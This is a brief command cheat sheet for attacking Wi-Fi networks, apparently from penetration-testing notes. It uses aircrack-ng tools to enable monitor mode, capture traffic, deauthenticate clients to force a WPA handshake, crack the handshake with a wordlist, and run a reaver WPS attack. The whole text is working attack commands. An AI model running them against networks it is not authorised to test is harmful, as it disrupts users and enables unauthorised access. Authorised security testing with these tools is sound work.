
```
# Aircrack-ng suite
airmon-ng start wlan0                        # enable monitor mode
airodump-ng wlan0mon                         # list nearby APs
airodump-ng -c <channel> --bssid <bssid> -w capture wlan0mon

aireplay-ng --deauth 10 -a <bssid> wlan0mon  # deauth to force handshake

aircrack-ng -w rockyou.txt -b <bssid> capture-01.cap   # crack handshake

# WPS attack (if in scope)
reaver -i wlan0mon -b <bssid> -vv
```